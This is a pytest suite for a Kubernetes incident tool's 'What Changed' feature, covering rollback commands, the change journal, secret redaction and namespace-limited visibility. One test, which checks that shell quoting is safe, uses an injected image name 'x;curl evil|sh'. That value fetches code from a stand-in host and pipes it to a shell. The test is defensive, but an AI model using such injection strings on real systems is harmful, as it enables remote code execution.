"""What Changed: finds the change behind an incident, says only what the facts support, undoes it
with a complete command, never keeps a value, and shows nobody more than they may read."""

import asyncio
import json
import shlex
from datetime import UTC, datetime, timedelta
from typing import Any

import pytest
from fastapi.testclient import TestClient
from kubernetes.client import ApiClient
from kubernetes.client.exceptions import ApiException
from sqlalchemy import select

from kubeiq.agent import service as agent_service
from kubeiq.agent.prompts import build_incident_context
from kubeiq.auth import repository as audit
from kubeiq.changes import cluster, journal, spec
from kubeiq.changes.models import Change, ChangeDetail, problem
from kubeiq.changes.service import ChangeFinder
from kubeiq.clusters.kube import CLIENT_MANAGER, FIX_MANAGER
from kubeiq.collectors.models import (
    AutoscalerSnapshot,
    Condition,
    ContainerSnapshot,
    EventRecord,
    EvidenceBundle,
    Gap,
    NodeSnapshot,
    PodSnapshot,
    Scope,
    ServiceSnapshot,
    WorkloadSnapshot,
)
from kubeiq.core.config import Settings, get_settings
from kubeiq.db.models import ChangeEntry, ChangeState
from kubeiq.db.session import get_sessionmaker
from kubeiq.detectors.correlate import correlate
from kubeiq.detectors.models import Incident
from kubeiq.detectors.registry import run_detectors
from kubeiq.watch import service as watch
from tests.test_settings import KUBECONFIG
from tests.test_watch import CLUSTER, diagnosis, incidents, report

NOW = datetime(2026, 12, 21, 12, 0, tzinfo=UTC)
SECRET = "hunter2-Sup3rSecret"  # noqa: S105 - planted, to prove it is never kept
NEXT = "corr3ct-horse"
WEB = "Deployment/shop/web"


def ago(minutes: float) -> datetime:
    return NOW - timedelta(minutes=minutes)


def iso(at: datetime) -> str:
    return at.strftime("%Y-%m-%dT%H:%M:%SZ")


def template(image: str = "shop/web:1.4.2", config: bool = True, **env: str) -> dict[str, Any]:
    container = {
        "name": "app",
        "image": image,
        "env": [{"name": k, "value": v} for k, v in env.items()],
        "resources": {"limits": {"memory": "256Mi"}},
    }
    body: dict[str, Any] = {"containers": [container]}
    if config:
        body["volumes"] = [{"name": "config", "configMap": {"name": "web-config"}}]
    return {"metadata": {"labels": {"app": "web"}}, "spec": body}


def workload(
    kind: str = "Deployment",
    tpl: dict[str, Any] | None = None,
    generation: int = 1,
    replicas: int = 2,
    written: datetime | None = None,
    manager: str = "kubectl-set",
    down_since: datetime | None = None,
) -> WorkloadSnapshot:
    managed = {"manager": manager, "fieldsV1": {"f:spec": {"f:template": {}}}}
    raw = {
        "metadata": {
            "name": "web",
            "namespace": "shop",
            "uid": "u-web",
            "generation": generation,
            "creationTimestamp": iso(ago(600)),
            "managedFields": [managed | {"time": iso(written)}] if written else [],
        },
        "spec": {
            "replicas": replicas,
            "selector": {"matchLabels": {"app": "web"}},
            "template": tpl or template(),
        },
    }
    available = Condition(
        type="Available",
        status="False" if down_since else "True",
        since=down_since or ago(600),
    )
    return WorkloadSnapshot(
        ref=f"{kind}/shop/web",
        kind=kind,  # type: ignore[arg-type]
        name="web",
        namespace="shop",
        desired=replicas,
        ready=max(0, replicas - 1),
        available=max(0, replicas - 1),
        updated=1,
        conditions=[available] if kind == "Deployment" else [],
        raw=raw,
    )


def pod(revision: str = "new", **kw: Any) -> PodSnapshot:
    container = ContainerSnapshot(
        name="app",
        image="shop/web:1.5.0",
        state="waiting",
        reason="CrashLoopBackOff",
        restart_count=3,
        last_exit_code=1,
    )
    defaults: dict[str, Any] = {
        "ref": "Pod/shop/web-new-abcde",
        "name": "web-new-abcde",
        "namespace": "shop",
        "phase": "Running",
        "owner": f"ReplicaSet/web-{revision}",
        "labels": {"app": "web", "pod-template-hash": revision},
        "containers": [container],
        "created_at": ago(10),
        "unhealthy": True,
    }
    return PodSnapshot(**(defaults | kw))


def backoff(first: datetime, involved: str = "Pod/shop/web-new-abcde") -> EventRecord:
    return EventRecord(
        ref="Event/shop/e1",
        type="Warning",
        reason="BackOff",
        message="Back-off restarting failed container",
        involved=involved,
        first_seen=first,
        last_seen=NOW,
    )


def bundle(namespace: str | None = None, cluster_id: str = "t", **kw: Any) -> EvidenceBundle:
    defaults: dict[str, Any] = {
        "workloads": [workload()],
        "pods": [pod()],
        "events": [backoff(ago(6))],
        "nodes": [node("n1")],
    }
    scope = Scope(cluster_id=cluster_id, namespace=namespace)
    return EvidenceBundle(scope=scope, collected_at=NOW, **(defaults | kw))


def node(name: str, created: datetime | None = None, cordoned: bool = False) -> NodeSnapshot:
    return NodeSnapshot(
        ref=f"Node/{name}",
        name=name,
        ready=True,
        created_at=created or ago(60 * 24 * 30),
        uid=f"u-{name}",
        unschedulable=cordoned,
    )


def replicaset(revision: int, tpl: dict[str, Any], at: datetime, **notes: str) -> dict[str, Any]:
    mark = {1: "old", 2: "new"}.get(revision, f"r{revision}")
    return {
        "metadata": {
            "name": f"web-{mark}",
            "labels": {"app": "web", "pod-template-hash": mark},
            "annotations": {cluster.REVISION: str(revision)} | notes,
            "creationTimestamp": iso(at),
            "ownerReferences": [{"uid": "u-web"}],
        },
        "spec": {"template": tpl},
    }


def configmap(
    data: dict[str, str],
    version: int = 1,
    edited: datetime | None = None,
    applied: dict[str, str] | None = None,
) -> dict[str, Any]:
    fields = {"f:data": {f"f:{key}": {} for key in data}}
    writes = [{"manager": "kubectl-client-side-apply", "fieldsV1": fields, "time": iso(ago(600))}]
    if edited:
        writes.append({"manager": "kubectl-edit", "fieldsV1": fields, "time": iso(edited)})
    notes = {cluster.APPLIED: json.dumps({"data": applied})} if applied is not None else {}
    return {
        "metadata": {
            "name": "web-config",
            "namespace": "shop",
            "uid": "u-cm",
            "resourceVersion": str(version),
            "creationTimestamp": iso(ago(600)),
            "managedFields": writes,
            "annotations": notes,
        },
        "data": data,
    }


class Cluster:
    """The few API paths What Changed reads."""

    def __init__(self) -> None:
        self.replicasets: list[dict[str, Any]] = []
        self.revisions: list[dict[str, Any]] = []
        self.configmaps: list[dict[str, Any]] = []
        self.events: list[dict[str, Any]] = []
        self.calls: list[str] = []
        self.refuse: set[str] = set()

    def get(
        self, api: Any, path: str, query: Any = None, accept: str = "application/json"
    ) -> dict[str, Any]:
        self.calls.append(path)
        last = path.rsplit("/", 1)[-1]
        if last in self.refuse:
            raise ApiException(status=403, reason="Forbidden")
        if last == "replicasets":
            return {"items": self.replicasets}
        if last == "controllerrevisions":
            return {"items": self.revisions}
        if last == "events":
            wanted = dict(query)["fieldSelector"].rsplit("reason=", 1)[-1]
            return {"items": [e for e in self.events if e["reason"] == wanted]}
        if last == "configmaps":
            return {"items": [{"metadata": c["metadata"]} for c in self.configmaps]}
        for item in self.configmaps:
            if path.endswith(f"/configmaps/{item['metadata']['name']}"):
                return item
        raise ApiException(status=404, reason="Not Found")


@pytest.fixture
def kube(monkeypatch: pytest.MonkeyPatch) -> Cluster:
    fake = Cluster()
    monkeypatch.setattr(cluster, "get_json", fake.get)
    monkeypatch.setattr(journal, "get_json", fake.get)
    return fake


def only(b: EvidenceBundle) -> Incident:
    found = correlate(run_detectors(b))
    assert len(found) == 1, [i.title for i in found]
    return found[0]


def find(b: EvidenceBundle, finder: ChangeFinder | None = None) -> list[Change]:
    incident = only(b)
    finder = finder or ChangeFinder(b.scope.cluster_id)
    return asyncio.run(finder.find(ApiClient(), b, [incident]))[incident.id]


def rolled(kube: Cluster, at: datetime, after: dict[str, Any] | None = None) -> None:
    kube.replicasets = [
        replicaset(1, template(), ago(600)),
        replicaset(2, after or template("shop/web:1.5.0"), at),
    ]


def record(b: EvidenceBundle) -> int:
    async def run() -> int:
        async with get_sessionmaker()() as session:
            return await journal.record(session, ApiClient(), b)

    return asyncio.run(run())


def rows(table: Any) -> list[Any]:
    async def run() -> list[Any]:
        async with get_sessionmaker()() as session:
            return list((await session.scalars(select(table))).all())

    return asyncio.run(run())


# --- comparing specs ------------------------------------------------------------------------


def test_a_diff_shows_plain_values_and_hides_secret_ones() -> None:
    before = template(LOG_LEVEL="info", DB_PASSWORD=SECRET, API=f"https://u:{SECRET}@db/x")
    after = template(
        "shop/web:1.5.0", LOG_LEVEL="debug", DB_PASSWORD=NEXT, API="https://u:other@db/x"
    )
    old, new = spec.flatten(before), spec.flatten(after)
    assert SECRET not in json.dumps([old, new]) and NEXT not in json.dumps(new)
    details = {d.what: d for d in spec.diff(old, new)}
    assert details["Image of app"].after == "shop/web:1.5.0"
    assert (details["LOG_LEVEL in app"].before, details["LOG_LEVEL in app"].after) == (
        "info",
        "debug",
    )
    for name in ("DB_PASSWORD in app", "API in app"):
        assert details[name].hidden and details[name].before is details[name].after is None
    assert spec.diff(old, spec.flatten(before)) == []


def test_controller_labels_are_not_a_change_and_a_restart_is_only_a_restart() -> None:
    tpl = template()
    noisy = {**tpl, "metadata": {"labels": {"app": "web", "pod-template-hash": "x"}}}
    assert spec.diff(spec.flatten(tpl), spec.flatten(noisy)) == []
    noisy["metadata"]["annotations"] = {spec.RESTARTED_AT: "2026-12-21T11:00:00Z"}
    assert [d.part for d in spec.diff(spec.flatten(tpl), spec.flatten(noisy))] == ["restart"]


@pytest.mark.parametrize(
    ("detail", "text"),
    [
        (("image", "Image of app", "a:1", "a:2"), "the image went from 1 to 2"),
        (("image", "Image of app", "a:1", "b:1"), "the image went from a:1 to b:1"),
        (("env", "MODE in app", "x", "y"), "MODE in app went from x to y"),
        (
            ("resources", "Memory limit of app", "1Gi", "64Mi"),
            "the memory limit of app went from 1Gi to 64Mi",
        ),
        (
            ("other", "Annotation checksum/config", None, None),
            "the annotation checksum/config was changed",
        ),
    ],
)
def test_a_change_reads_as_a_sentence(detail: tuple[Any, ...], text: str) -> None:
    part, what, before, after = detail
    change = Change(kind="rollout", ref=WEB, namespace="shop", at=NOW, title="", details=[
        ChangeDetail(part=part, what=what, before=before, after=after)
    ])  # fmt: skip
    assert spec.clause(change) == text


# --- what the cluster remembers -------------------------------------------------------------


def test_the_image_change_is_named_with_its_rollback(client: TestClient, kube: Cluster) -> None:
    rolled(kube, at=ago(10))
    (change,) = find(bundle(workloads=[workload(written=ago(10))]))
    assert change.headline == "Broke 4 minutes after the image went from 1.4.2 to 1.5.0"
    assert change.rollback == ["kubectl rollout undo deployment/web -n shop --to-revision=1"]
    assert change.via == "kubectl" and change.by is None
    assert change.relation == "The failing pods run this version"


def test_no_claim_when_it_was_already_broken(client: TestClient, kube: Cluster) -> None:
    rolled(kube, at=ago(10))
    (change,) = find(bundle(workloads=[workload(down_since=ago(300))]))
    assert change.headline is None and change.rollback  # listed, not blamed


def test_no_claim_when_the_change_cannot_cause_this(client: TestClient, kube: Cluster) -> None:
    rolled(kube, at=ago(10), after=template(LOG_LEVEL="debug"))
    waiting = ContainerSnapshot(
        name="app", image="shop/web:9", state="waiting", reason="ImagePullBackOff"
    )
    (change,) = find(bundle(pods=[pod(containers=[waiting])]))
    assert change.title == "LOG_LEVEL in app was added" and change.headline is None


def test_changes_after_the_start_or_long_before_are_left_out(
    client: TestClient, kube: Cluster
) -> None:
    rolled(kube, at=ago(3))  # the failure is six minutes old
    assert find(bundle()) == []
    rolled(kube, at=ago(60 * 30))
    assert find(bundle(workloads=[workload()])) == []


def test_a_rollout_the_failing_pods_never_got_is_left_out(
    client: TestClient, kube: Cluster
) -> None:
    """The pods still run the old version: the newer one did not break them."""
    rolled(kube, at=ago(10))
    assert find(bundle(pods=[pod("old")])) == []


def test_a_revision_that_came_back_is_dated_by_the_write(client: TestClient, kube: Cluster) -> None:
    kube.replicasets = [
        replicaset(2, template(), ago(300)),
        replicaset(3, template("shop/web:1.5.0"), ago(600), **{cluster.REUSED: "1"}),
    ]
    (change,) = find(bundle(workloads=[workload(written=ago(8))], pods=[pod("r3")]))
    assert change.at == ago(8) and change.rollback[0].endswith("--to-revision=2")


def test_a_statefulset_rollback_also_replaces_the_stuck_pod(
    client: TestClient, kube: Cluster
) -> None:
    def revision(number: int, tpl: dict[str, Any], at: datetime) -> dict[str, Any]:
        return {
            "metadata": {
                "name": f"web-{number}",
                "creationTimestamp": iso(at),
                "ownerReferences": [{"uid": "u-web"}],
            },
            "revision": number,
            "data": {"spec": {"template": tpl}},
        }

    kube.revisions = [
        revision(1, template(), ago(600)),
        revision(2, template("shop/web:1.5.0"), ago(10)),
    ]
    broken = pod(
        ref="Pod/shop/web-1",
        name="web-1",
        owner="StatefulSet/web",
        labels={"app": "web", "controller-revision-hash": "web-2"},
    )
    fine = broken.model_copy(
        update={"ref": "Pod/shop/web-0", "unhealthy": False, "created_at": ago(500)}
    )
    b = bundle(
        workloads=[workload("StatefulSet")],
        pods=[broken, fine],
        events=[backoff(ago(6), "Pod/shop/web-1")],
    )
    (change,) = find(b)
    assert change.headline and change.rollback == [
        "kubectl rollout undo statefulset/web -n shop --to-revision=1",
        "kubectl delete pod web-1 -n shop",
    ]
    # Connected with a role from before What Changed: nothing is found, nothing fails.
    kube.refuse = {"controllerrevisions"}
    assert find(b) == []


def test_a_configmap_edit_is_named_and_put_back(client: TestClient, kube: Cluster) -> None:
    good, bad = {"mode": "ok", "token": SECRET}, {"mode": "broken", "token": SECRET}
    kube.configmaps = [configmap(bad, edited=ago(9), applied=good)]
    (change,) = find(bundle())
    assert change.headline == "Broke 3 minutes after key mode in ConfigMap web-config changed"
    assert change.rollback == [
        "kubectl apply view-last-applied configmap/web-config -n shop | kubectl apply -n shop -f -",
        "kubectl rollout restart deployment/web -n shop",
    ]
    assert SECRET not in change.model_dump_json() and "broken" not in change.model_dump_json()

    # Nothing holds the old value: the command opens the ConfigMap and the note says what to do.
    kube.configmaps = [configmap(bad, edited=ago(9))]
    (change,) = find(bundle())
    assert change.rollback[0] == "kubectl edit configmap/web-config -n shop"
    assert "KubeiQ stores no values" in (change.rollback_note or "")
    assert change.title == "ConfigMap web-config was edited"  # which key is not known: not said

    # A key added since is not removed by apply, so it is not offered as the way back.
    kube.configmaps = [configmap({**good, "extra": "1"}, edited=ago(9), applied=good)]
    assert find(bundle())[0].rollback[0].startswith("kubectl edit")


def test_an_edit_the_pods_have_not_read_is_left_out(client: TestClient, kube: Cluster) -> None:
    tpl = template(config=False)
    tpl["spec"]["containers"][0]["envFrom"] = [{"configMapRef": {"name": "web-config"}}]
    kube.configmaps = [configmap({"mode": "x"}, edited=ago(9))]
    running = ContainerSnapshot(name="app", image="a", state="running", started_at=ago(200))
    stale = pod(containers=[running], created_at=ago(200))
    b = bundle(workloads=[workload(tpl=tpl)], pods=[stale])
    assert find(b) == []


def test_scaling_counts_unless_an_autoscaler_did_it(client: TestClient, kube: Cluster) -> None:
    kube.events = [
        {
            "reason": "ScalingReplicaSet",
            "message": "Scaled down replica set web-old from 3 to 0",
            "lastTimestamp": iso(ago(5)),
        }
    ]
    service = ServiceSnapshot(
        ref="Service/shop/web",
        name="web",
        namespace="shop",
        type="ClusterIP",
        selector={"app": "web"},
    )
    b = bundle(services=[service], pods=[], events=[], workloads=[workload(replicas=0)])
    (change,) = find(b)
    assert change.title == "web was scaled from 3 to 0 replicas"
    assert change.rollback == ["kubectl scale deployment/web --replicas=3 -n shop"]
    assert change.headline is None  # nothing shows when the Service lost its pods

    scaler = AutoscalerSnapshot(
        ref="HorizontalPodAutoscaler/shop/web",
        name="web",
        namespace="shop",
        target=WEB,
        max_replicas=5,
    )
    assert find(b.model_copy(update={"autoscalers": [scaler]})) == []
    unread = [Gap(collector="horizontalpodautoscalers", error="Forbidden")]
    assert find(b.model_copy(update={"gaps": unread})) == []


def test_the_undo_command_quotes_an_odd_image_name() -> None:
    odd = ChangeDetail(part="image", what="Image of web", before="x;curl evil|sh", after="web:2")
    command = journal._set_images("Deployment", "shop", "web", [odd])[0]
    assert shlex.split(command)[4] == "web=x;curl evil|sh"


def test_a_node_that_left_is_listed_for_the_whole_cluster_only(
    client: TestClient, kube: Cluster
) -> None:
    kube.events = [
        {
            "reason": "RemovingNode",
            "involvedObject": {"kind": "Node", "name": "n2"},
            "firstTimestamp": iso(ago(9)),
        }
    ]
    pending = pod(
        phase="Pending",
        containers=[],
        conditions=[
            Condition(
                type="PodScheduled",
                status="False",
                reason="Unschedulable",
                message="0/1 nodes are available: 1 Insufficient memory.",
            ),
            Condition(type="Ready", status="False", since=ago(6)),
        ],
    )
    (change,) = find(bundle(pods=[pending], events=[]))
    assert change.title == "Node n2 left the cluster" and change.namespace is None
    # A scan of one namespace is read by people who may see only that namespace.
    assert find(bundle("shop", pods=[pending], events=[])) == []


# --- the journal ----------------------------------------------------------------------------


def test_the_journal_records_spec_changes_and_nothing_else(
    client: TestClient, kube: Cluster
) -> None:
    kube.configmaps = [configmap({"mode": "ok", "token": SECRET})]
    first = bundle(workloads=[workload(tpl=template(DB_PASSWORD=SECRET))])
    assert record(first) == 0  # the first look is a baseline

    def later(minutes: int, **kw: Any) -> EvidenceBundle:
        return bundle(**kw).model_copy(update={"collected_at": NOW + timedelta(minutes=minutes)})

    kube.calls.clear()
    same = later(5, workloads=[workload(tpl=template(DB_PASSWORD=SECRET))])
    assert record(same) == 0
    assert kube.calls == ["/api/v1/configmaps"]  # one metadata list, no values read

    kube.configmaps = [configmap({"mode": "bad", "token": SECRET}, version=2)]
    moved = workload(
        tpl=template("shop/web:1.5.0", DB_PASSWORD=NEXT),
        generation=2,
        replicas=5,
        written=NOW + timedelta(minutes=7),
    )
    assert record(later(10, workloads=[moved])) == 3
    entries = {e.data["change"]["kind"]: e.data["change"] for e in rows(ChangeEntry)}
    assert (
        entries["rollout"]["title"]
        == "The image went from 1.4.2 to 1.5.0, and 1 more field changed"
    )
    assert entries["rollout"]["since"] is None  # dated by the write itself
    assert entries["scale"]["title"] == "web was scaled from 2 to 5 replicas"
    assert entries["scale"]["since"]  # only known to be between two scans
    assert entries["config"]["details"][0]["what"] == "Key mode"

    kept = json.dumps([r.data for r in [*rows(ChangeEntry), *rows(ChangeState)]])
    assert SECRET not in kept and NEXT not in kept and '"bad"' not in kept


def test_autoscaler_moves_and_rewrites_of_the_same_values_are_not_changes(
    client: TestClient, kube: Cluster
) -> None:
    scaler = AutoscalerSnapshot(
        ref="HorizontalPodAutoscaler/shop/web",
        name="web",
        namespace="shop",
        target=WEB,
        max_replicas=9,
    )
    kube.configmaps = [configmap({"mode": "ok"})]
    record(bundle(autoscalers=[scaler]))
    kube.configmaps = [configmap({"mode": "ok"}, version=7)]
    assert record(bundle(autoscalers=[scaler], workloads=[workload(generation=9, replicas=8)])) == 0


def test_the_journal_sees_nodes_come_go_and_get_cordoned(client: TestClient, kube: Cluster) -> None:
    record(bundle(nodes=[node("n1"), node("n2")]))
    assert record(bundle(nodes=[], gaps=[Gap(collector="nodes", error="Forbidden")])) == 0
    assert record(bundle(nodes=[node("n1", cordoned=True), node("n3", created=NOW)])) == 3
    titles = {e.data["change"]["title"]: e.data["change"]["rollback"] for e in rows(ChangeEntry)}
    assert titles == {
        "Node n1 was cordoned": ["kubectl uncordon n1"],
        "Node n2 left the cluster": [],
        "Node n3 joined the cluster": [],
    }
    assert all(e.namespace is None for e in rows(ChangeEntry))


def test_the_journal_stays_bounded(
    client: TestClient, kube: Cluster, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(journal, "MAX_PER_OBJECT", 3)
    for generation in range(1, 8):
        image = f"shop/web:{generation}"
        record(bundle(workloads=[workload(tpl=template(image), generation=generation)]))
    assert len(rows(ChangeEntry)) == 3

    async def prune(clusters: set[str], days: int, now: datetime) -> None:
        async with get_sessionmaker()() as session:
            await journal.prune(session, clusters, days, now)

    asyncio.run(prune({"t"}, 14, NOW + timedelta(days=1)))
    assert len(rows(ChangeEntry)) == 3
    asyncio.run(prune({"t"}, 14, NOW + timedelta(days=15)))
    assert rows(ChangeEntry) == [] and rows(ChangeState)
    asyncio.run(prune(set(), 14, NOW))  # the cluster is gone
    assert rows(ChangeState) == []


def test_a_new_encryption_key_starts_the_journal_over(
    client: TestClient, kube: Cluster, monkeypatch: pytest.MonkeyPatch
) -> None:
    kube.configmaps = [configmap({"mode": "ok"})]
    record(bundle())
    real = cluster.fingerprint
    monkeypatch.setattr(journal, "fingerprint", lambda v: real("other" + v))
    monkeypatch.setattr(cluster, "fingerprint", lambda v: real("other" + v))
    kube.configmaps = [configmap({"mode": "ok"}, version=2)]
    assert record(bundle()) == 0  # every fingerprint differs, and nothing changed


def test_the_journal_completes_what_the_cluster_knows(client: TestClient, kube: Cluster) -> None:
    """The cluster knows when; the journal knows which keys, and whether apply restores them."""
    kube.configmaps = [configmap({"mode": "v2", "size": "1"})]
    record(bundle().model_copy(update={"collected_at": ago(20)}))
    edited = configmap(
        {"mode": "v3", "size": "1"}, version=2, edited=ago(9), applied={"mode": "v1", "size": "1"}
    )
    kube.configmaps = [edited]
    record(bundle())
    (change,) = find(bundle())
    assert change.at == ago(9) and change.title == "Key mode in ConfigMap web-config changed"
    # The last applied value (v1) is not the one from before the edit (v2): do not bring it back.
    assert change.rollback[0] == "kubectl edit configmap/web-config -n shop"
    assert "Set mode back" in (change.rollback_note or "")


def test_the_journal_is_off_with_zero_days(
    client: TestClient, kube: Cluster, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(get_settings(), "change_journal_days", 0)
    rolled(kube, at=ago(10))
    changes = find(bundle(), ChangeFinder("t", record=True))
    assert changes[0].headline and rows(ChangeState) == []  # the cluster's memory still works


# --- who, and who may see -------------------------------------------------------------------


def _audit(at: datetime, action: str = "k8s.edit") -> None:
    async def run() -> None:
        async with get_sessionmaker()() as session:
            await audit.record(
                session, "amira", action, target="deployments/web", cluster_id="t", namespace="shop"
            )
            event = (await audit.list_audit(session, 1))[0]
            event.created_at = at
            await session.commit()

    asyncio.run(run())


def test_a_change_made_in_kubeiq_names_the_person(client: TestClient, kube: Cluster) -> None:
    rolled(kube, at=ago(10))
    _audit(ago(10) + timedelta(seconds=1))
    here = workload(written=ago(10), manager=CLIENT_MANAGER)
    assert find(bundle(workloads=[here]))[0].by == "amira"
    # Written by kubectl in the same second: not hers.
    assert find(bundle(workloads=[workload(written=ago(10))]))[0].by is None


def test_a_fix_applied_in_kubeiq_names_the_person_too(client: TestClient, kube: Cluster) -> None:
    rolled(kube, at=ago(10))
    _audit(ago(10) + timedelta(seconds=1), "k8s.fix")
    found = find(bundle(workloads=[workload(written=ago(10), manager=FIX_MANAGER)]))[0]
    assert (found.by, found.via) == ("amira", "KubeiQ")


def test_people_see_only_the_changes_they_may_read(client: TestClient) -> None:
    client.post("/api/v1/settings/kubeconfigs", json={"name": "staging", "content": KUBECONFIG})

    def member(name: str, namespace: str) -> TestClient:
        body = {"username": name, "password": f"{name}-pass1"}
        user = client.post("/api/v1/users", json=body).json()
        project = {
            "name": name,
            "scopes": [{"cluster_id": CLUSTER, "namespaces": [namespace]}],
            "members": [{"user_id": user["id"], "role": "viewer"}],
        }
        asyncio.run(_add_project(project))
        signed_in = TestClient(client.app)
        assert signed_in.post("/api/v1/auth/login", json=body).status_code == 200
        return signed_in

    own = Change(kind="rollout", ref=WEB, namespace="shop", at=NOW, title="own", headline="Broke")
    gone = Change(kind="node", ref="Node/n2", namespace=None, at=NOW, title="node")
    other = Change(
        kind="config", ref="ConfigMap/billing/x", namespace="billing", at=NOW, title="other"
    )

    async def store() -> None:
        async with get_sessionmaker()() as session:
            found = diagnosis(WEB, changes=[gone, own, other])
            await watch.sync(session, report(found), datetime.now(UTC))

    asyncio.run(store())
    viewer, stranger = member("viewer", "shop"), member("stranger", "billing")
    assert [c["title"] for c in incidents(viewer)[0]["changes"]] == ["own"]
    assert incidents(stranger) == []
    assert [c["title"] for c in incidents(client)[0]["changes"]] == ["node", "own", "other"]


async def _add_project(project: dict[str, Any]) -> None:
    from kubeiq.db.models import Project, ProjectMember

    async with get_sessionmaker()() as session:  # past the free plan's one project
        row = Project(name=project["name"], scopes=project["scopes"])
        session.add(row)
        await session.flush()
        for m in project["members"]:
            session.add(ProjectMember(project_id=row.id, user_id=m["user_id"], role=m["role"]))
        await session.commit()


# --- in a diagnosis -------------------------------------------------------------------------


def test_a_diagnosis_carries_its_changes_and_survives_without(
    client: TestClient, kube: Cluster, monkeypatch: pytest.MonkeyPatch
) -> None:
    rolled(kube, at=ago(10))

    async def collected(*args: Any) -> EvidenceBundle:
        return bundle()

    monkeypatch.setattr(agent_service, "collect_evidence", collected)

    def run(finder: ChangeFinder | None) -> Any:
        settings = Settings(llm_model=None)
        scope = Scope(cluster_id="t")
        found = agent_service.diagnose(ApiClient(), scope, settings, None, changes=finder)
        return asyncio.run(found).diagnoses[0]

    assert run(ChangeFinder("t")).changes[0].headline
    assert run(None).changes is None
    monkeypatch.setattr(cluster, "rollouts", lambda *a: 1 / 0)
    broken = run(ChangeFinder("t"))
    assert broken.changes is None and broken.root_cause  # not looked at, not "nothing changed"


def test_the_model_reads_the_same_facts_without_secrets(client: TestClient, kube: Cluster) -> None:
    rolled(kube, at=ago(10), after=template("shop/web:1.5.0", DB_PASSWORD=SECRET))
    b = bundle()
    incident, changes = only(b), find(b)
    context = build_incident_context(incident, b, changes)
    assert "The image went from 1.4.2 to 1.5.0" in context and "--to-revision=1" in context
    assert SECRET not in context

    # Watch's answers reach people limited to a namespace: nothing from outside it goes in.
    outside = Change(kind="node", ref="Node/n2", namespace=None, at=NOW, title="node")
    assert ChangeFinder("t", record=True).for_model(incident, [outside, *changes]) == changes
    assert ChangeFinder("t").for_model(incident, [outside]) == [outside]


def test_watch_looks_once_and_keeps_the_answer(client: TestClient, kube: Cluster) -> None:
    async def scan(changes: list[Change] | None, **kw: Any) -> Any:
        async with get_sessionmaker()() as session:
            await watch.sync(session, report(diagnosis(WEB, changes=changes, **kw)), NOW)
            return watch.changes_of((await watch.open_incidents(session))[0])

    own = Change(kind="rollout", ref=WEB, namespace="shop", at=NOW, title="own")
    assert asyncio.run(scan(None)) is None  # could not look: asked again at the next scan
    assert asyncio.run(scan([own])) == [own]
    assert asyncio.run(scan(None)) == [own]
    assert asyncio.run(scan(None, title="web: OOMKilled")) is None  # another problem now

    # The count of restarts is in the title; it moves at every scan and is the same problem.
    crashing = "web: Container 'app' keeps crashing ({} restarts)"
    assert asyncio.run(scan([own], title=crashing.format(8))) == [own]
    assert asyncio.run(scan(None, title=crashing.format(9))) == [own]

    b = bundle()
    incident = only(b)
    finder = ChangeFinder("t", known={WEB: problem(incident.title)})
    assert asyncio.run(finder.find(ApiClient(), b, [incident])) == {}
    assert not [c for c in kube.calls if c.endswith("replicasets")]
